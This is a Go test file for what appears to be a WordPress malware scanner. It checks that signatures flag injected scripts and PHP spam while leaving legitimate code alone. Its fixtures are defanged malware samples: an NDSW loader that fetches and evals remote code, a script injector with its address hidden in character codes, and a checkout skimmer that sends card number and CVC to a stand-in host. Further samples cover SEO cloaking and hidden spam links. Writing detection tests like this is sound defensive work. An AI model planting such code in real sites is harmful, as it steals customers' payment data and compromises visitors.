package checks

import (
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/encodia/wpatrol/internal/discovery"
	"github.com/encodia/wpatrol/internal/findings"
	"github.com/encodia/wpatrol/internal/yara"
)

// legitScript is the start of an ordinary minified script.
var legitScript = "/*! app.min.js */\n" + strings.Repeat("(function($){$('.menu-toggle').on('click',function(){$(this).toggleClass('open')})})(jQuery);\n", 40)

// Injections below are modelled on published analyses of real
// infections, shortened and with addresses replaced.
const (
	ndsw           = `;if(typeof ndsw==="undefined"){(function(I,h){var D={I:0x176,h:0x17b},_0x2c4b=a;while(!![]){try{var x=parseInt(_0x2c4b(D.I))/0x1;if(x===h)break;}catch(e){}}}(J,0x7a2b1));var ndsw=true,HttpClient=function(){this.get=function(r,G){var E=new XMLHttpRequest();E.open('GET',r,!![]);E.send(null);};},rand=function(){return Math.random().toString(0x24).substr(0x2);};(function(){var X=navigator,Z=document;if(Z.referrer&&!Z.referrer.includes(location.hostname)){var V=new HttpClient(),K='https://example.invalid/wp-content/plugins/x/x.php?id='+rand();V.get(K,function(r){eval(r)});}})();};`
	balada         = `;(function(){var s=document.createElement('script');s.src=String.fromCharCode(104,116,116,112,115,58,47,47,101,120,97,109,112,108,101,46,105,110,118,97,108,105,100,47,106,46,106,115);document.head.appendChild(s);})();`
	obfuscatedTail = `;var _0x3a1f=['\x63\x72\x65\x61\x74\x65','\x73\x72\x63'];(function(_0x1b2c3d,_0x4e5f6a){var _0x2b3c4d=function(_0x5d6e7f){while(--_0x5d6e7f){_0x1b2c3d['push'](_0x1b2c3d['shift']());}};_0x2b3c4d(++_0x4e5f6a);}(_0x3a1f,0x1a3));var _0x4a5b=function(_0x1c2d3e,_0x5f6a7b){_0x1c2d3e=_0x1c2d3e-0x0;var _0x2e3f4a=_0x3a1f[_0x1c2d3e];return _0x2e3f4a;};var _0x9c8d7e=document[_0x4a5b('0x0')+'Element']('script');`
	skimmerJS      = `var _0x1f2e=['value','#billing_email','cardnumber','cvc'],_0x2a3b=0,_0x4c5d=1,_0x6e7f=2,_0x8091=3;var _0x3d4c=function(_0x5b6a){return _0x1f2e[_0x5b6a]};jQuery('#place_order').on('click',function(){var _0x7e8f={c:jQuery('input[name='+_0x3d4c(2)+']').val(),v:jQuery('input[name='+_0x3d4c(3)+']').val()};var _0x9a0b=new Image();_0x9a0b.src='https://example.invalid/i.gif?d='+btoa(JSON.stringify(_0x7e8f));});`
)

func TestJavaScriptSignatures(t *testing.T) {
	cases := []struct {
		name, content string
		want          findings.Severity // Info: no match
	}{
		{"NDSW appended", legitScript + ndsw, findings.Critical},
		{"address as character codes", legitScript + balada, findings.Critical},
		{"address as hex character codes", `var u=String.fromCharCode(0x68,0x74,0x74,0x70,0x73,0x3a);`, findings.Critical},
		{"eval of atob", "x();eval(atob('ZG9jdW1lbnQud3JpdGUoMSk='));", findings.Critical},
		{"script from an IP address", `var s=document.createElement('script');s.src='//203.0.113.7/j.js';`, findings.High},
		{"skimmer", skimmerJS, findings.Critical},
		{"obfuscated code appended", legitScript + obfuscatedTail + strings.Repeat(obfuscatedTail, 2), findings.High},

		// Legitimate scripts.
		{"plain script", legitScript, findings.Info},
		{"obfuscated from the start", obfuscatedTail + legitScript, findings.Info},
		{"payment form", `const card = elements.create('cardNumber'); fetch('/wp-json/pay', {method:'POST'}); var cvc = 1;`, findings.Info},
		{"character codes", `String.fromCharCode(72,101,108,108,111)`, findings.Info},
		{"loader of a CDN", `var s=document.createElement('script');s.src='https://cdn.example.com/a.js';`, findings.Info},
		{"user agent and redirect", `if(navigator.userAgent.match(/iPhone/)){window.location='/mobile'}`, findings.Info},
	}
	for _, c := range cases {
		name := matchJSFile([]byte(c.content))
		got := findings.Info
		if name != "" {
			got = signatureSeverity(name)
		}
		if got != c.want {
			t.Errorf("%s: %v (%s), want %v", c.name, got, name, c.want)
		}
	}
}

func TestPageSignatures(t *testing.T) {
	cases := []struct {
		name, content string
		want          bool
	}{
		{"cloaking", `<?php if (stripos($_SERVER['HTTP_USER_AGENT'], 'googlebot') !== false) { echo file_get_contents('http://example.invalid/spam/?p=' . $_SERVER['REQUEST_URI']); exit; }`, true},
		{"hidden links", `<?php ?><div style="position:absolute;left:-9999px"><a href="https://example.invalid/">buy viagra online</a> <a href="https://example.invalid/c">cialis</a></div>`, true},
		{"gambling spam", `<?php echo '<p>Situs slot gacor terpercaya, daftar judi online maxwin</p>';`, true},
		{"script in base64", `<?php echo base64_decode('PHNjcmlwdCBzcmM9Imh0dHBzOi8vZXhhbXBsZS5pbnZhbGlkL2ouanMiPjwvc2NyaXB0Pg==');`, true},
		{"NDSW in a theme", "<?php wp_footer(); ?><script>" + ndsw + "</script>", true},
		{"address as chr()", `<?php $u = chr(104).chr(116).chr(116).chr(112).chr(115);`, true},

		{"cloaking, user agent read at the top", "<?php\n$ua = strtolower($_SERVER['HTTP_USER_AGENT']);\n" + strings.Repeat("// padding\n", 80) + "if (strpos($ua, 'googlebot') !== false) {\n\techo @file_get_contents(\"https://example.invalid/links.txt\");\n}", true},
		{"cloaking, page fetched first", `<?php $spam = file_get_contents('http://example.invalid/p'); if (preg_match('/googlebot/i', $_SERVER['HTTP_USER_AGENT'])) { echo $spam; }`, true},

		// A device detection library lists Googlebot among the user agents
		// and fetches a geolocation service far away from it.
		{"device detection library", "<?php class Mobile_Detect {\n protected static $utilities = array('Bot' => 'Googlebot|facebookexternalhit|bingbot');\n public function getUserAgent() { return $_SERVER['HTTP_USER_AGENT']; }\n" + strings.Repeat(" public function f() { return 1; }\n", 100) + " public static function ip() { return json_decode(file_get_contents('http://ipinfo.io/json')); }\n}", false},
		{"bot detection", `<?php if ( preg_match( '/googlebot|bingbot/i', $_SERVER['HTTP_USER_AGENT'] ) ) { return; } $r = wp_remote_get( $url );`, false},
		{"casino review", `<?php ?><p>Our casino review</p><a href="/casino">read more</a>`, false},
		{"hidden menu", `<?php ?><nav style="display:none"><a href="/about">About</a></nav>`, false},
		{"one word", `<?php echo 'togel';`, false},
	}
	for _, c := range cases {
		got := matchPHPFile([]byte(c.content))
		if (got != "") != c.want {
			t.Errorf("%s: matched %q, want %v", c.name, got, c.want)
		}
		// Not looked for in database values.
		if c.want && !strings.Contains(c.name, "chr") && matchSignature([]byte(c.content)) != "" {
			t.Errorf("%s: matched as PHP code", c.name)
		}
	}
}

// TestCorpus scans a directory of legitimate plugins and themes (unpacked
// from wordpress.org) and fails on every match: WPATROL_CORPUS=dir.
func TestCorpus(t *testing.T) {
	dir := os.Getenv("WPATROL_CORPUS")
	if dir == "" {
		t.Skip("WPATROL_CORPUS not set")
	}
	// WPATROL_RULES adds YARA rules (files or directories, separated by
	// commas): a rule set must give no matches either.
	var rules *yara.Rules
	if r := os.Getenv("WPATROL_RULES"); r != "" {
		var err error
		if rules, err = yara.Load(strings.Split(r, ","), nil); err != nil {
			t.Fatal(err)
		}
		t.Logf("%d rules from %d files, %d skipped", rules.Len(), rules.Files, len(rules.Skipped))
	}
	files := 0
	filepath.WalkDir(dir, func(path string, d fs.DirEntry, err error) error {
		if err != nil || !d.Type().IsRegular() {
			return nil
		}
		name := strings.ToLower(d.Name())
		isJS := strings.HasSuffix(name, ".js") || strings.HasSuffix(name, ".mjs")
		if !isJS && !isPHP(name) {
			return nil
		}
		info, _ := d.Info()
		data, err := readHeadTail(path, info.Size())
		if err != nil {
			return nil
		}
		files++
		got := matchPHPFile(data)
		if isJS {
			got = matchJSFile(data)
		}
		if got != "" {
			t.Errorf("%s: %s", path, got)
		}
		if rules != nil {
			if i, err := rules.Match(t.Context(), ruleFile(data, info.Size())); err != nil {
				t.Errorf("%s: %v", path, err)
			} else if i >= 0 {
				t.Errorf("%s: %s", path, ruleMessage(rules.Rule(i)))
			}
		}
		return nil
	})
	t.Logf("%d files", files)
}

func TestContentMalwareScripts(t *testing.T) {
	content := t.TempDir()
	p := func(rel string) string { return filepath.Join(content, filepath.FromSlash(rel)) }
	write(t, p("plugins/forms/assets/forms.min.js"), legitScript+ndsw)
	write(t, p("themes/shop/js/menu.js"), legitScript+obfuscatedTail+obfuscatedTail+obfuscatedTail)
	write(t, p("themes/shop/footer.php"), `<?php wp_footer(); ?><div style="display:none"><a href="https://example.invalid/">cheap cialis</a></div>`)
	write(t, p("plugins/forms/assets/clean.js"), legitScript)
	write(t, p("uploads/2026/11/x.js"), ndsw) // uploads has its own check

	fs, err := NewContentMalware(nil).Run(t.Context(), discovery.Site{WebRoot: "/srv/site", ContentDir: content})
	identified(t, fs)
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]findings.Severity{}
	for _, f := range fs {
		rel, _ := filepath.Rel(content, f.Path)
		got[filepath.ToSlash(rel)] = f.Severity
	}
	want := map[string]findings.Severity{
		"plugins/forms/assets/forms.min.js": findings.Critical,
		"themes/shop/js/menu.js":            findings.High,
		"themes/shop/footer.php":            findings.High,
	}
	if len(got) != len(want) {
		t.Errorf("findings: %v", got)
	}
	for k, v := range want {
		if got[k] != v {
			t.Errorf("%s: %v, want %v", k, got[k], v)
		}
	}
}
